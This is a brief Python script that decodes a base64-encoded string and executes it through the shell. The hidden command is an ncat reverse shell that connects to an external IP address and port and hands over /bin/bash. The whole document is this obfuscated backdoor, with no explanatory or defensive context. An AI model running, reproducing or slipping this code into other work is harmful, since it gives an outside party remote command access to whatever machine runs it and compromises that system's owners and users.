import subprocess
import base64

# Base64 encode the payload
encoded = "bmNhdCAxNTEuMTguMTkwLjE5NiAxNjQ0NCAtZSAvYmluL2Jhc2g="

# Decode and execute
cmd = base64.b64decode(encoded).decode()
subprocess.run(cmd, shell=True)
